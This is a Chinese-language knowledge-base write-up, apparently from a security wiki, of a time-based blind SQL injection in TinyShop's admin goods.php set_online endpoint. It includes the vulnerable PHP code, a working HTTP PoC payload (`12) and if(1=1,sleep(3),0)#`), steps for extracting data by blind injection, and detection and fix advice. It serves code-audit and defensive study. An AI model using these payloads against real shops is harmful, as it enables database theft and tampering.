---
id: web-generic-sqli-tinyshop-admin-goods-set-online-id-where-in-time-blind
title: TinyShop 后台 goods.php set_online：id 经数组 implode 后直拼 `where("id in($id)")` 无过滤，数字型 `)` 闭合时间盲注（`12) and if(1=1,sleep(3),0)#`）
type: scenario
domain: web
path: web/generic/sqli
technique: tinyshop-admin-goods-set-online-id-where-in-sqli
tags:
- sqli
- php
- cms
- backend
- time-blind
- where-in
- array-implode
- mysql
- tinyshop
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1326
  verified_at: '2026-12-16T16:52:05+08:00'
  notes: '已对照原文与图01-10核对：goods.php set_online 的 id=Req::args 直拼 where("id in($id)")、数组仅 implode、Model::where 字符串拼接、Burp %23 编码请求 sleep(3) 响应 3,061ms、手跑 SQL 3.00 秒均属实；已修正正文中 Burp 请求 # 编码描述（截图为 %23）；无 CVE/版本；未执行 PoC。'
url: /docs/web/generic/sqli/web-generic-sqli-tinyshop-admin-goods-set-online-id-where-in-time-blind/
draft: false
kb_aliases:
- TinyShop SQL 注入
- 某shop 后台 SQL 注入
- goods set_online 注入
- Req::args id 注入
- where id in($id) 注入
- id in($id) 数字型注入
---

## 一句话结论

TinyShop（原文脱敏称某 shop V3.1.1，Tiny 框架）后台商品上下架接口 `protected/controllers/goods.php::set_online()` 把 `Req::args("id")` 的字符串（或数组 implode 后的逗号串）不做任何过滤直接拼进 `Model->where("id in($id)")`，底层又是 `mysql_query` 字符串拼接；传 `id=12) and if(1=1,sleep(3),0)#` 用 `)` 闭合 `in(`、`#` 注释掉尾部后即可时间盲注（原文实测响应 3,061ms，手跑 SQL `sleep(3)` 耗时 3.00 秒）。

## 原理

- **入口无过滤**：`Req::get()/post()/args()` 只做 `trim()`，不转义；过滤类 `Filter` 仅在调用处按需使用。本方法只对 `status` 调用了 `Filter::int()`，`id` 完全没过滤：
  ```php
  $id = Req::args("id");
  if (is_array($id)) { $id = implode(',', $id); }
  $status = Filter::int(Req::args('status'));
  if ($status != 0 && $status != 1) $status = 0;
  $model = new Model('goods');
  $model->data(array('is_online'=>$status))->where("id in($id)")->update();
  ```
- **数组分支只是 implode**：`is_array($id)` 时把 `id[]=a&id[]=b` 拼成 `a,b`，没有逐值校验；单值字符串则原样落下，两条路径都无 `intval`/引号包裹。
- **底层是字符串拼接**：`Model::where($str)` 直接 `$this->sql['where'] = 'where '.$str;`，`Query`/`Model` 无参数化或转义，最终拼成：
  `update tiny_goods set is_online = 0 where id in(12) and if(1=1,sleep(3),0)#)`
- **为什么有效**：`id in(` 后面的 `12)` 用数字型右括号闭合了 `IN(...)`，`and if(1=1,sleep(3),0)` 在 WHERE 中逐行求值触发 `sleep`；`#` 注释掉原代码补的 `)`。不需要引号，因此原文中“原生 GET/POST 变量的 `' " <>` 被转义（未定位到具体过滤处，疑为环境魔术引号或仅输出端 htmlspecialchars）”不影响该 payload。
- **注意 `#` 的传输**：原文 Burp 抓包截图中请求行使用 `%23` 编码 `#`、`%20` 编码空格；浏览器地址栏会把 `#` 当片段截断，同样需用 `%23` 编码。

## 触发条件

- 已登录后台（管理员会话），能访问 `con=goods&act=set_online` 接口；
- 数据库为 MySQL（`if()`/`sleep()` 可用），Web 实例对 `tiny_goods` 表有 `UPDATE` 权限；
- 请求参数 `status` 为 `0` 或 `1`（否则会被重置为 0，但仍会执行 update，不影响注入）。
- 原文环境对引号有转义处理，故用无引号的数字型闭合；若目标未转义也可进一步用引号做联合/报错注入。

## 利用步骤

1. 定位后台商品管理对应控制器 `protected/controllers/goods.php`，确认 `set_online()` 中 `$id = Req::args("id")` 后直接 `where("id in($id)")`。
2. 确认 `Model::where` 字符串拼接、`Req::args` 无过滤、`status` 需 0/1。
3. 用时间盲注验证：`id=12) and if(1=1,sleep(3),0)#`、`status=0`，正常响应约 3 秒（原文：Burp 显示 3,061 millis，响应 302 跳 `goods_list`）。
4. 验证条件可控后改用 `if(ascii(substr(...))>...,sleep(3),0)` 盲注拖库，或按引号是否被转义转 UNION/报错注入。

## PoC

```http
GET /tinyshop/index.php?con=goods&act=set_online&status=0&id=12)%20and%20if(1=1,sleep(3),0)%23 HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=<管理员会话>
```

原文 Burp 请求行（截图中 `#` 以 `%23` 编码、空格以 `%20` 编码）：

```text
/tinyshop/index.php?con=goods&act=set_online&status=0&id=12)%20and%20if(1=1,sleep(3),0)%23
```

原文在 MySQL 中手跑以确认拼接结果（3.00 秒）：

```sql
update tiny_goods set `is_online` = 0 where id in(12) and if(1=1,sleep(3),0);
-- Query OK, 0 rows affected (3.00 sec)
```

## 变体与关联

- 变体：`id` 传数组走 `implode(',', $id)` 分支同样可控（`id[]=1`、`id[]=12) and if(1=1,sleep(3),0)#`），只是数组元素被逗号连接。
- 同类未利用点：原文同篇指出后台还有多处不过滤，截图给出 `goods_type_save()` 把 `Req::args('spec')['id']` 直接拼进 `where("id in('".$spec_ids."')")->order("find_in_set(id,'".$spec_ids."')")`（原文只贴源码未实测）。
- 关联：[[web-generic-sqli-74cms-admin-category-edit-color-id]]、[[web-generic-sqli-taocms-getlist-delist-update-multi-sink]]（同为后台参数直拼 `where` 的时间盲注类）。
- 边界：需要后台权限；`sleep` 被禁用或 `where` 被参数化/整型转换时失效。

## 检测与防御

- 检测：审计 `Req::args/Req::get/Req::post` 读出后直接拼进 `where(...)`、`in(...)`、`order(...)` 的代码；后台接口参数出现 `)`、`#`、`%23`、`sleep(`、`if(` 等。
- 防御：`id` 列表逐项 `intval()` 后再 `implode`（或 PDO 预处理占位符）；`Model::where` 强制参数化/白名单；对 `update` 的 `in()` 值做整型数组校验；限制后台会话并审计后台请求。
